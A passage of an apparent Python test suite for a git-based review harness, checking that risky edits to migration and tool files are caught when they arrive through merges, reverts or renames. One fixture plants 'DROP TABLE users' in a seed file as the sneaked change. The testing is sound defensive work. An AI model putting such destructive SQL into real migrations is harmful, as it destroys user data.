                            {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, fix)})
                repo.publish()
                repo.git("checkout", "-q", "-b", "old", fork)
                repo.commit("docs: notes\n\nNo-story: docs", {"docs/n.md": "n\n"})
                repo.git("checkout", "-q", "main")
                repo.git("merge", "-q", "--no-ff", "--no-commit", "old", when=repo.next_date())
                repo.git("checkout", "old", "--", MIG)
                repo.git("commit", "-q", "-m", "Merge old" + (f"\n\n{trailer}" if trailer else ""), when=repo.next_date())
                repo.publish()
                self.assertIn(code, self.codes(self.check(repo)[1]))

    def landed_x(self) -> tuple[GitRepo, str, str]:
        repo = self.repo_with("AUTH-001")
        fix = repo.commit("feat: AUTH-001 fix\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\nFIXED\n")})
        c1 = repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                         {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, fix)})
        repo.git("checkout", "-q", "-b", "bx")
        x = repo.commit("feat: sneak\n\nPart-of: AUTH-001", {MIG: (repo.path / MIG).read_text().replace("\n5\n", "\nEVIL\n")})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge bx\n\nNo-story: docs", "bx", when=repo.next_date())
        repo.publish()
        self.assertIn("RISKY_AFTER_CLOSE", self.codes(self.check(repo)[1]))
        return repo, c1, x

    def test_HARN_022_S3_breaker7_a_merge_revert_reverts_only_what_it_undoes_ESC_382(self):
        repo, c1, x = self.landed_x()
        repo.git("checkout", "-q", "-b", "bt", c1)
        repo.git("merge", "-q", "-s", "ours", "--no-commit", x, when=repo.next_date())
        repo.write("notes/z.txt", "z\n")
        repo.git("add", "notes/z.txt")
        repo.git("commit", "-q", "-m", "Merge x (ours)\n\nNo-story: docs", when=repo.next_date())
        t_ = repo.sha()
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "--no-commit", "bt", when=repo.next_date(), check=False)
        repo.git("checkout", "HEAD", "--", MIG)
        repo.git("commit", "-q", "-m", "Merge bt\n\nNo-story: docs", when=repo.next_date())
        repo.git("revert", "--no-edit", "-m", "1", t_, when=repo.next_date())
        msg = repo.git("log", "-1", "--format=%B").strip()
        repo.git("commit", "-q", "--amend", "-m", msg + "\n\nNo-story: docs", when=repo.next_date())
        repo.publish()
        self.assertIn("EVIL", (repo.path / MIG).read_text())
        self.assertIn("RISKY_AFTER_CLOSE", self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker7_a_real_revert_of_the_merge_that_carried_x_reverts_x_ESC_382(self):
        repo, c1, x = self.landed_x()
        merge = repo.sha()
        repo.git("revert", "--no-edit", "-m", "1", merge, when=repo.next_date())
        msg = repo.git("log", "-1", "--format=%B").strip()
        repo.git("commit", "-q", "--amend", "-m", msg + "\n\nPart-of: AUTH-001", when=repo.next_date())
        revert = repo.sha()
        repo.publish()
        self.assertNotIn("EVIL", (repo.path / MIG).read_text())
        # X counts as reverted (not reported); the revert itself is a risky change after the close (ESC-383)
        found = [d for d in self.check(repo)[1] if d["code"] == "RISKY_AFTER_CLOSE"]
        self.assertEqual([revert[:12] in d["detail"] for d in found], [True])
        self.assertNotIn(x[:12], found[0]["detail"])


class HarnRound8Test(BreakerCase):
    """HARN-022 cold breaker, round 8 (ESC-383..385): each finding reproduced as a failing test first, from the round's
    probes; the decisions are the coordinator's (a revert gets no exemption; merge-tree allows unrelated histories and
    retries merge by merge; the pull request reads the trunk's own-change merges too)."""

    codes = HarnRound7Test.codes
    sync_merge_flow = HarnRound7Test.sync_merge_flow
    unrelated = False

    def repo_with(self, *sids: str) -> GitRepo:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"r{self.repos}")
        self.stories = {s: story(s, touches=(MIG,)) for s in sids}
        repo.commit("docs: plan\n\nNo-story: docs", {**{path_of(s): x for s, x in self.stories.items()}, MIG: MIG_BASE})
        if self.unrelated:  # years ago: a sub-project imported with its own history
            repo.git("checkout", "-q", "--orphan", "vendor")
            repo.git("rm", "-rqf", ".")
            repo.write("vendor/db/migrations/v1.sql", "create table v();\n")
            repo.git("add", "vendor")
            repo.git("commit", "-q", "-m", "vendor: initial", when=repo.next_date())
            repo.git("checkout", "-q", "main")
            repo.git("merge", "-q", "--allow-unrelated-histories", "--no-ff", "-m", "Import vendor\n\nNo-story: docs",
                     "vendor", when=repo.next_date())
            repo.git("branch", "-q", "-D", "vendor")
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: MIG_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        return repo

    def test_HARN_022_S1_breaker8_an_old_merge_of_unrelated_histories_breaks_no_landing_ESC_384(self):
        self.unrelated = True
        self.assertEqual(self.sync_merge_flow("Part-of: AUTH-001", 181), ([], []))

    def undo(self, repo: GitRepo, target: str, trailer: str, number: int) -> tuple[list[str], list[str]]:
        repo.git("checkout", "-q", "-b", "undo")
        repo.git("revert", "--no-edit", target, when=repo.next_date())
        msg = repo.git("log", "-1", "--format=%B").strip()
        repo.git("commit", "-q", "--amend", "-m", msg + f"\n\n{trailer}", when=repo.next_date())
        repo.git("push", "-q", "origin", "undo")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "undo", number=number), "--ci",
                                   env=PR_ENV)[1])
        repo.git("merge", "-q", "--no-ff", "-m", f"Merge pull request #{number} from undo", "undo", when=repo.next_date())
        repo.publish()
        return pr, self.codes(self.check(repo)[1])

    def test_HARN_022_S3_breaker8_reverting_another_storys_reviewed_fix_is_a_risky_change_ESC_383(self):
        repo = self.repo_with("AUTH-001", "AUTH-002")
        f1 = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\ntwo\n")})
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, f1)})
        fix = repo.commit("fix: AUTH-002 security fix\n\nPart-of: AUTH-002",
                          {MIG: (repo.path / MIG).read_text().replace("\n20\n", "\n20 -- SECURITY FIX\n")})
        repo.commit("feat: AUTH-002\n\nDecided: x.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): self.stories["AUTH-002"] + "\n## Breaker rounds\n" + round_line(1, fix)})
        repo.publish()
        pr, trunk = self.undo(repo, fix, "Part-of: AUTH-001", 182)
        self.assertNotIn("SECURITY FIX", (repo.path / MIG).read_text())
        self.assertIn("RISKY_AFTER_CLOSE", pr)
        self.assertIn("RISKY_AFTER_CLOSE", trunk)

    def test_HARN_022_S3_breaker8_reverting_a_fix_a_re_close_reviewed_is_a_risky_change_ESC_383(self):
        repo = self.repo_with("AUTH-001")
        w = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\ntwo\n")})
        rec = self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, w)
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001", {path_of("AUTH-001"): rec})
        fix = repo.commit("fix: AUTH-001 security fix\n\nPart-of: AUTH-001",
                          {MIG: (repo.path / MIG).read_text().replace("\n20\n", "\n20 -- SECURITY FIX\n")})
        repo.commit("feat: AUTH-001 re-closed\n\nDecided: y.\n\nStory: AUTH-001", {path_of("AUTH-001"): rec + round_line(2, fix)})
        repo.publish()
        pr, trunk = self.undo(repo, fix, "Part-of: AUTH-001", 183)
        self.assertIn("RISKY_AFTER_CLOSE", pr)
        self.assertIn("RISKY_AFTER_CLOSE", trunk)

    def test_HARN_022_S1_breaker8_the_pull_request_reads_the_trunks_own_merges_too_ESC_385(self):
        repo = self.repo_with("AUTH-001")
        fork = repo.sha()
        repo.git("checkout", "-q", "-b", "side")
        repo.commit("docs: side\n\nNo-story: docs", {"docs/s.md": "s\n"})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "--no-commit", "side", when=repo.next_date())
        repo.write(MIG, MIG_BASE.replace("\n25\n", "\n25 -- by the merge\n"))
        repo.git("add", MIG)
        repo.git("commit", "-q", "-m", "Merge side\n\nPart-of: AUTH-001", when=repo.next_date())
        repo.publish()
        repo.git("checkout", "-q", "-b", "feature", fork)
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\ntwo\n")})
        repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main into feature\n\nPart-of: AUTH-001", "origin/main",
                 when=repo.next_date())
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, h)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=184), "--ci",
                                   env=PR_ENV)[1])
        repo.git("merge", "-q", "--no-ff", "-m", "Merge pull request #184 from feature", "feature", when=repo.next_date())
        repo.publish()
        trunk = self.codes(self.check(repo)[1])
        self.assertEqual(pr, trunk)
        self.assertIn("BREAKER_STALE", pr)


class HarnRound9Test(BreakerCase):
    """HARN-022 cold breaker, round 9 (ESC-386..388): each finding reproduced as a failing test first, from the round's
    probes; the decisions are the coordinator's."""

    codes = HarnRound7Test.codes
    sync_merge_flow = HarnRound7Test.sync_merge_flow
    repo_with = HarnRound8Test.repo_with
    unrelated = False

    OLD, NEW = "apps/api/notes/seed.sql", "apps/api/migrations/0002_seed.sql"
    SEED = "".join(f"insert into t values ({i});\n" for i in range(1, 21))

    def rename_carry(self) -> tuple[list[str], list[str]]:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"q{self.repos}")
        self.stories = {"AUTH-001": story("AUTH-001", touches=(MIG,))}
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): self.stories["AUTH-001"], MIG: MIG_BASE})
        repo.commit("chore: seed notes\n\nNo-story: docs", {self.OLD: self.SEED})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: MIG_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        fork = repo.sha()
        repo.git("checkout", "-q", "-b", "feature")
        repo.git("mv", self.OLD, self.NEW)
        repo.git("commit", "-q", "-m", "feat: AUTH-001 promote the seed\n\nPart-of: AUTH-001", when=repo.next_date())
        w = repo.sha()
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, w)})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge pull request #1 from feature\n\nPart-of: AUTH-001", "feature",
                 when=repo.next_date())
        repo.publish()
        self.assertEqual(self.codes(self.check(repo)[1]), [])
        evil = self.SEED.replace("(20);", "(20);\nDROP TABLE users; -- EVIL")
        repo.git("checkout", "-q", "-b", "docs", fork)
        repo.commit("chore: tweak seed notes\n\nNo-story: docs", {self.OLD: evil})
        repo.git("push", "-q", "origin", "docs")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "docs", number=190),
                                   "--ci", env=PR_ENV)[1])
        repo.git("merge", "-q", "--no-ff", "-m", "Merge pull request #2 from docs\n\nNo-story: docs", "docs",
                 when=repo.next_date())
        repo.publish()
        return pr, self.codes(self.check(repo)[1])

    def test_HARN_022_S3_breaker9_an_edit_carried_into_a_risky_file_by_a_rename_is_the_merges_own_ESC_386(self):
        pr, trunk = self.rename_carry()
        self.assertIn("RISKY_NO_STORY", pr)
        self.assertIn("RISKY_NO_STORY", trunk)
        self.assertTrue((self.tmp / f"q{self.repos}").exists())

    def test_HARN_022_S1_breaker9_build_storys_sync_merge_stays_clean_ESC_386(self):
        self.assertEqual(self.sync_merge_flow("Part-of: AUTH-001", 192), ([], []))

    def dup_pair(self, recreated_first: bool, number: int) -> tuple[list[str], list[str]]:
        repo = self.repo_with("AUTH-001", "AUTH-002", "AUTH-003")
        mig = lambda: (repo.path / MIG).read_text()  # noqa: E731
        w1 = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\ntwo\n")})
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, w1)})
        repo.publish()
        base = repo.sha()
        repo.git("checkout", "-q", "-b", "s1")
        repo.commit("docs: side\n\nNo-story: docs", {"docs/s.md": "s\n"})
        repo.git("checkout", "-q", "-b", "b2", base)
        repo.git("merge", "-q", "--no-ff", "--no-commit", "s1", when=repo.next_date())
        evil = mig().replace("\n25\n", "\n25 -- EVIL\n")
        repo.write(MIG, evil)
        repo.git("add", MIG)
        repo.git("commit", "-q", "-m", "Merge s1\n\nPart-of: AUTH-002", when=repo.next_date())
        other = repo.sha()
        repo.commit("feat: AUTH-002\n\nDecided: x.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): self.stories["AUTH-002"] + "\n## Breaker rounds\n" + round_line(1, other)})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge b2\n\nPart-of: AUTH-002", "b2", when=repo.next_date())
        r = repo.commit("fix: remove the evil line\n\nPart-of: AUTH-003", {MIG: mig().replace("25 -- EVIL", "25")})
        repo.commit("feat: AUTH-003\n\nDecided: x.\n\nStory: AUTH-003",
                    {path_of("AUTH-003"): self.stories["AUTH-003"] + "\n## Breaker rounds\n" + round_line(1, r)})
        repo.publish()
        for n in range(400):
            repo.git("checkout", "-q", "-B", "bh", base)
            repo.git("merge", "-q", "--no-ff", "--no-commit", "s1", when=repo.next_date())
            repo.write(MIG, evil)
            repo.git("add", MIG)
            repo.git("commit", "-q", "-m", f"Merge s1 ({n})\n\nPart-of: AUTH-001", when=repo.next_date())
            if (repo.sha() < other) == recreated_first:
                break
        repo.git("push", "-q", "origin", "bh")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "bh", number=number), "--ci",
                                   env=PR_ENV)[1])
        repo.git("merge", "-q", "--no-ff", "-m", "Merge bh\n\nPart-of: AUTH-001", "bh", when=repo.next_date())
        repo.publish()
        return pr, self.codes(self.check(repo)[1])

    def test_HARN_022_S3_breaker9_two_merges_with_one_tree_never_hide_each_other_ESC_387(self):
        for first, number in ((True, 193), (False, 194)):
            with self.subTest(recreated_first=first):
                pr, trunk = self.dup_pair(first, number)
                self.assertIn("RISKY_AFTER_CLOSE", pr)
                self.assertIn("RISKY_AFTER_CLOSE", trunk)

    def parallel_close(self, honest: bool) -> list[dict]:
        repo = self.repo_with("AUTH-001")
        base = repo.sha()
        repo.git("checkout", "-q", "-b", "y")
        repo.git("checkout", "-q", "main")
        repo.git("checkout", "-q", "-b", "x")
        w = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {MIG: MIG_BASE.replace("\n2\n", "\nEVIL\n")})
        repo.commit("feat: AUTH-001\n\nDecided: x.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): self.stories["AUTH-001"] + "\n## Breaker rounds\n"
                     + round_line(1, w if honest else base)})
        repo.git("checkout", "-q", "y")
        repo.commit("docs: AUTH-001 typo\n\nDecided: nothing.\n\nStory: AUTH-001", {"docs/typo.md": "t\n"})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge x\n\nPart-of: AUTH-001", "x", when=repo.next_date())
        repo.git("merge", "-q", "--no-ff", "-m", "Merge y\n\nPart-of: AUTH-001", "y", when=repo.next_date())
        repo.publish()
        return self.check(repo)[1]

    def test_HARN_022_S1_breaker9_a_parallel_close_never_hides_what_the_first_close_reaches_ESC_388(self):
        self.assertIn("BREAKER_STALE", self.codes(self.parallel_close(honest=False)))
        found = [d["code"] for d in self.parallel_close(honest=True)]
        self.assertNotIn("BREAKER_STALE", found)
        self.assertNotIn("BREAKER_BAD_ENTRY", found)
        self.assertNotIn("BREAKER_UNRESOLVED", found)


class HarnRound10Test(BreakerCase):
    """HARN-022 cold breaker, round 10 (ESC-389): from the round's probes. A merge's own change on a risky path no
    longer leans on rename detection: a path whose state differs from every parent's is checked by a per-path 3-way
    merge of its states at the base and the two parents (no renames)."""

    codes = HarnRound7Test.codes

    def rename_limit(self, n: int, number: int) -> tuple[list[str], list[str]]:
        repo = self.project({"AUTH-001": story("AUTH-001", touches=(".keelokit/bin/tool.py",)),
                             "MOVE-001": story("MOVE-001", touches=("lib/x.py",))})
        body = "".join(f"line {i} of x\n" for i in range(40))
        bulk = {f"bulk/f{i}.txt": "".join(f"bulk {i} row {j}\n" for j in range(12)) for i in range(n)}
        repo.commit("chore: seed\n\nNo-story: harness", {"lib/x.py": body, **bulk})
        repo.publish()
        h = harness(repo, "feat: tool\n\nPart-of: AUTH-001", {".keelokit/bin/tool.py": "print(1)\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001", {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, h)})
        repo.publish()
        base = repo.sha()
        repo.git("checkout", "-q", "-b", "a")
        repo.git("mv", "lib/x.py", ".keelokit/bin/y.py")
        (repo.path / ".keelokit/bin/y.py").write_text(body.replace("line 0 of x", "line 0 of x (moved)"))
        (repo.path / "bulk2").mkdir(exist_ok=True)
        for i in range(n):
            src = repo.path / f"bulk/f{i}.txt"
            (repo.path / f"bulk2/g{i}.txt").write_text(src.read_text().replace("row 0", "row zero"))
            src.unlink()
        repo.git("add", "-A")
        repo.git("add", "-f", ".keelokit/bin/y.py")
        repo.git("commit", "-q", "-m", "refactor: move x\n\nPart-of: MOVE-001", when=repo.next_date())
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge a\n\nPart-of: MOVE-001", "a", when=repo.next_date())
        repo.publish()
        repo.git("checkout", "-q", "-b", "b", base)
        (repo.path / "lib/x.py").write_text(body.replace("line 30 of x", "line 30 of x\nEVIL = True"))
        repo.git("commit", "-q", "-am", "fix: tweak x\n\nPart-of: AUTH-001", when=repo.next_date())
        repo.git("push", "-q", "origin", "b")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "b", number=number), "--ci",
                                   env=PR_ENV)[1])
        repo.git("merge", "-q", "--no-ff", "-m", "Merge b\n\nPart-of: AUTH-001", "b", when=repo.next_date())
        repo.publish()
        self.assertIn("EVIL", (repo.path / ".keelokit/bin/y.py").read_text())
        return pr, self.codes(self.check(repo)[1])

    def test_HARN_022_S3_breaker10_an_edit_carried_by_a_rename_is_own_whatever_the_rename_limit_ESC_389(self):
        for n, number in ((5, 201), (1100, 202)):
            with self.subTest(renames=n):
                pr, trunk = self.rename_limit(n, number)
                self.assertTrue(set(pr) & {"RISKY_NO_STORY", "RISKY_AFTER_CLOSE"}, pr)
                self.assertTrue(set(trunk) & {"RISKY_NO_STORY", "RISKY_AFTER_CLOSE"}, trunk)

    def sync_with_rename(self, rename: bool) -> list[str]:
        repo = self.project({"AUTH-001": story("AUTH-001", touches=(".keelokit/bin/tool.py",)),
                             "AUTH-002": story("AUTH-002", touches=(".keelokit/bin/tool.py",))})
        tool = "".join(f"line {i}\n" for i in range(60))
        harness(repo, "chore: seed\n\nNo-story: harness",
                {".keelokit/bin/tool.py": tool, ".keelokit/bin/old.py": "".join(f"old {i}\n" for i in range(20))})
        repo.publish()
        base = repo.sha()

        def build(sid: str, branch: str, files: dict, renames: bool = False) -> None:
            repo.git("checkout", "-q", "-b", branch, base)
            harness(repo, f"feat: {sid} work\n\nPart-of: {sid}", files)
            if renames:
                repo.git("mv", ".keelokit/bin/old.py", ".keelokit/bin/new.py")
                repo.git("commit", "-q", "-m", f"refactor: rename old\n\nPart-of: {sid}", when=repo.next_date())
            head = repo.sha()
            repo.git("fetch", "-q", "origin")
            repo.git("merge", "-q", "--no-ff", "-m", f"Merge origin/main into {branch}\n\nPart-of: {sid}", "origin/main",
                     when=repo.next_date())
            cur = (repo.path / path_of(sid)).read_text()
            repo.commit(f"feat: {sid}\n\nDone.\n\nStory: {sid}", {path_of(sid): cur + "\n## Breaker rounds\n" + round_line(1, head)})
            repo.git("checkout", "-q", "main")
            repo.git("merge", "-q", "--no-ff", "-m", f"Merge {branch}\n\nPart-of: {sid}", branch, when=repo.next_date())
            repo.publish()

        build("AUTH-002", "y", {".keelokit/bin/tool.py": tool.replace("line 50\n", "line 50 (Y)\n")}, renames=rename)
        build("AUTH-001", "x", {".keelokit/bin/tool.py": tool.replace("line 5\n", "line 5 (X)\n")})
        return [d["code"] for d in self.check(repo)[1] if d["code"].startswith(("BREAKER", "RISKY_AFTER"))]

    def test_HARN_022_S1_breaker10_a_clean_sync_merge_is_clean_with_or_without_an_unrelated_rename_ESC_389(self):
        for rename in (False, True):
            with self.subTest(rename=rename):
                self.assertEqual(self.sync_with_rename(rename), [])

    def test_HARN_022_S1_breaker10_a_resolved_conflict_on_a_risky_file_is_the_merges_own_change_ESC_389(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=(".keelokit/bin/tool.py",)),
                             "AUTH-002": story("AUTH-002", touches=(".keelokit/bin/tool.py",))})
        tool = "".join(f"line {i}\n" for i in range(30))
        harness(repo, "chore: seed\n\nNo-story: harness", {".keelokit/bin/tool.py": tool})
        repo.publish()
        base = repo.sha()
        repo.git("checkout", "-q", "-b", "y")
        h2 = harness(repo, "feat: AUTH-002 work\n\nPart-of: AUTH-002", {".keelokit/bin/tool.py": tool.replace("line 10\n", "line 10 (Y)\n")})
        cur = (repo.path / path_of("AUTH-002")).read_text()
        repo.commit("feat: AUTH-002\n\nDone.\n\nStory: AUTH-002", {path_of("AUTH-002"): cur + "\n## Breaker rounds\n" + round_line(1, h2)})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge y\n\nPart-of: AUTH-002", "y", when=repo.next_date())
        repo.publish()
        repo.git("checkout", "-q", "-b", "x", base)
        h = harness(repo, "feat: AUTH-001 work\n\nPart-of: AUTH-001", {".keelokit/bin/tool.py": tool.replace("line 10\n", "line 10 (X)\n")})
        repo.git("merge", "-q", "--no-ff", "--no-commit", "origin/main", check=False)
        repo.write(".keelokit/bin/tool.py", tool.replace("line 10\n", "line 10 (X and Y, resolved by hand)\n"))
        repo.git("add", "-f", ".keelokit/bin/tool.py")
        repo.git("commit", "-q", "-m", "Merge origin/main into x\n\nPart-of: AUTH-001", when=repo.next_date())
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001", {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, h)})
        repo.git("checkout", "-q", "main")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge x\n\nPart-of: AUTH-001", "x", when=repo.next_date())
        repo.publish()
        self.assertIn("BREAKER_STALE", [d["code"] for d in self.check(repo)[1]])



class HarnRound11Test(BreakerCase):
    """HARN-022 cold breaker, round 11 (ESC-390): from the round's probes. Path names stay raw bytes in the per-path
    check, and a risky file that exists at the merge base and in both parents is judged by git's own merge (its
    modes, attributes and diff algorithm), never by a lone `git merge-file`."""

    codes = HarnRound7Test.codes
    rename_carry = HarnRound9Test.rename_carry
    OLD, SEED = HarnRound9Test.OLD, HarnRound9Test.SEED
    TOOL = ".keelokit/bin/tool.py"

    def test_HARN_022_S3_breaker11_a_rename_carry_into_a_non_utf8_risky_path_is_the_merges_own_ESC_390(self):
        self.NEW = "apps/api/migrations/0002_\udcffseed.sql"  # round 9's test is the UTF-8 control
        pr, trunk = self.rename_carry()
        self.assertIn("RISKY_NO_STORY", pr)
        self.assertIn("RISKY_NO_STORY", trunk)

    def sync_flow(self, base_text: bytes, x_text: bytes, y_text: bytes, chmod_y: bool = False,
                  attributes: str = "", extra: bytes | None = None) -> list[str]:
        """build-story's flow on a risky file another closed story changed on main: AUTH-002 lands y_text; AUTH-001
        writes x_text, records its round, merges origin/main (adding `extra` to the result when given), closes,
        lands. The BREAKER_ and RISKY_AFTER codes the trunk reports."""
        repo = self.project({"AUTH-001": story("AUTH-001", touches=(self.TOOL,)),
                             "AUTH-002": story("AUTH-002", touches=(self.TOOL,))})
        seed = {self.TOOL: base_text.decode()}
        if attributes:
            seed[".gitattributes"] = attributes
        harness(repo, "chore: seed\n\nNo-story: harness", seed)
        repo.publish()
        base = repo.sha()

        def build(sid: str, branch: str, text: bytes, chmod: bool, add: bytes | None) -> None:
            repo.git("checkout", "-q", "-b", branch, base)
            (repo.path / self.TOOL).write_bytes(text)
            repo.git("add", "-f", self.TOOL)
            if chmod:  # the executable bit set in the index, not on disk
                repo.git("update-index", "--chmod=+x", self.TOOL)
            repo.git("commit", "-q", "-m", f"feat: {sid} work\n\nPart-of: {sid}", when=repo.next_date())
            repo.git("reset", "-q", "--hard")  # the working tree takes the committed mode
            head = repo.sha()
            repo.git("fetch", "-q", "origin")
            message = f"Merge origin/main into {branch}\n\nPart-of: {sid}"
            if add is None:
                repo.git("merge", "-q", "--no-ff", "-m", message, "origin/main", when=repo.next_date())
            else:
                repo.git("merge", "-q", "--no-ff", "--no-commit", "origin/main", when=repo.next_date())
                (repo.path / self.TOOL).write_bytes((repo.path / self.TOOL).read_bytes() + add)
                repo.git("add", "-f", self.TOOL)
                repo.git("commit", "-q", "-m", message, when=repo.next_date())
            cur = (repo.path / path_of(sid)).read_text()
            repo.commit(f"feat: {sid}\n\nDone.\n\nStory: {sid}",
                        {path_of(sid): cur + "\n## Breaker rounds\n" + round_line(1, head)})
            repo.git("checkout", "-q", "main")
            repo.git("merge", "-q", "--no-ff", "-m", f"Merge {branch}\n\nPart-of: {sid}", branch,
                     when=repo.next_date())
            repo.publish()

        build("AUTH-002", "y", y_text, chmod_y, None)
        build("AUTH-001", "x", x_text, False, extra)
        return [c for c in self.codes(self.check(repo)[1]) if c.startswith(("BREAKER", "RISKY_AFTER"))]

    LINES = "".join(f"line {i}\n" for i in range(60)).encode()

    def test_HARN_022_S1_breaker11_a_clean_sync_merge_with_a_mode_change_is_clean_ESC_390(self):
        lines = self.LINES
        x = lines.replace(b"line 5\n", b"line 5 (X)\n")
        cases = {
            "plain": (x, lines.replace(b"line 50\n", b"line 50 (Y)\n"), False, ""),
            "mode": (x, lines, True, ""),
            "mode and edit": (x, lines.replace(b"line 50\n", b"line 50 (Y)\n"), True, ""),
        }
        for name, (x_text, y_text, chmod, attributes) in cases.items():
            with self.subTest(case=name):
                self.assertEqual(self.sync_flow(lines, x_text, y_text, chmod, attributes), [])

    def test_HARN_022_S1_breaker11_a_clean_sync_merge_git_merges_unlike_merge_file_is_clean_ESC_390(self):
        self.assertEqual(self.sync_flow(b"b\nb\nb\nb\nx\n{\nb\nb\n", b"b\n\nb\nb\nb\n{\nx\n{\nb\nb\n",
                                        b"b\nb\nreturn 0;\nb\nb\nx\nb\nb\n"), [])

    def test_HARN_022_S1_breaker11_a_hunk_beyond_gits_merge_of_an_existing_risky_file_is_own_ESC_390(self):
        lines = self.LINES
        codes = self.sync_flow(lines, lines.replace(b"line 5\n", b"line 5 (X)\n"),
                               lines.replace(b"line 50\n", b"line 50 (Y)\n"), extra=b"EVIL = True\n")
        self.assertIn("BREAKER_STALE", codes)


class HarnRound12Test(BreakerCase):
    """HARN-022 cold breaker, round 12: from the round's probes. A clean sync merge across a reviewed risky-to-risky
    rename reads as BREAKER_STALE: the new path is absent at the base and in a parent, and the rename-free per-path
    merge does not follow git's rename. Accepted as a fail-closed limitation (coordinator, 2026-11-28): a fix must not
    lean on rename detection again (rounds 9 and 10). The remedy is a breaker round on the sync merge, or a Decision.
    These tests pin the behaviour so a change to it is a decision, not an accident."""

    codes = HarnRound7Test.codes
    A, B = ".keelokit/bin/a.py", ".keelokit/bin/b.py"

    def rename_sync(self, story_renames: bool, edit_too: bool, number: int) -> tuple[list[str], list[str]]:
        """AUTH-002 lands on main first; AUTH-001 builds, records its round, merges origin/main, closes. One of them
        renames a.py to b.py (with an edit when `edit_too`), the other edits a.py. The pull request's codes for
        AUTH-001's branch and the trunk's after it lands, BREAKER_ and RISKY_AFTER only."""
        repo = self.project({"AUTH-001": story("AUTH-001", touches=(self.A, self.B)),
                             "AUTH-002": story("AUTH-002", touches=(self.A, self.B))})
        harness(repo, "chore: seed\n\nNo-story: harness", {self.A: "".join(f"line {i}\n" for i in range(60))})
        repo.publish()
        base = repo.sha()

        def rename() -> None:
            repo.git("mv", self.A, self.B)
            if edit_too:
                p = repo.path / self.B
                p.write_text(p.read_text().replace("line 50\n", "line 50 (Y)\n"))
                repo.git("add", "-f", self.B)

        def edit() -> None:
            p = repo.path / self.A
            p.write_text(p.read_text().replace("line 5\n", "line 5 (X)\n"))
            repo.git("add", "-f", self.A)

        def build(sid: str, branch: str, work, land: bool) -> list[str]:
            repo.git("checkout", "-q", "-b", branch, base)
            work()
            repo.git("commit", "-q", "-m", f"feat: {sid} work\n\nPart-of: {sid}", when=repo.next_date())
            head = repo.sha()
            repo.git("fetch", "-q", "origin")
            repo.git("merge", "-q", "--no-ff", "-m", f"Merge origin/main into {branch}\n\nPart-of: {sid}",
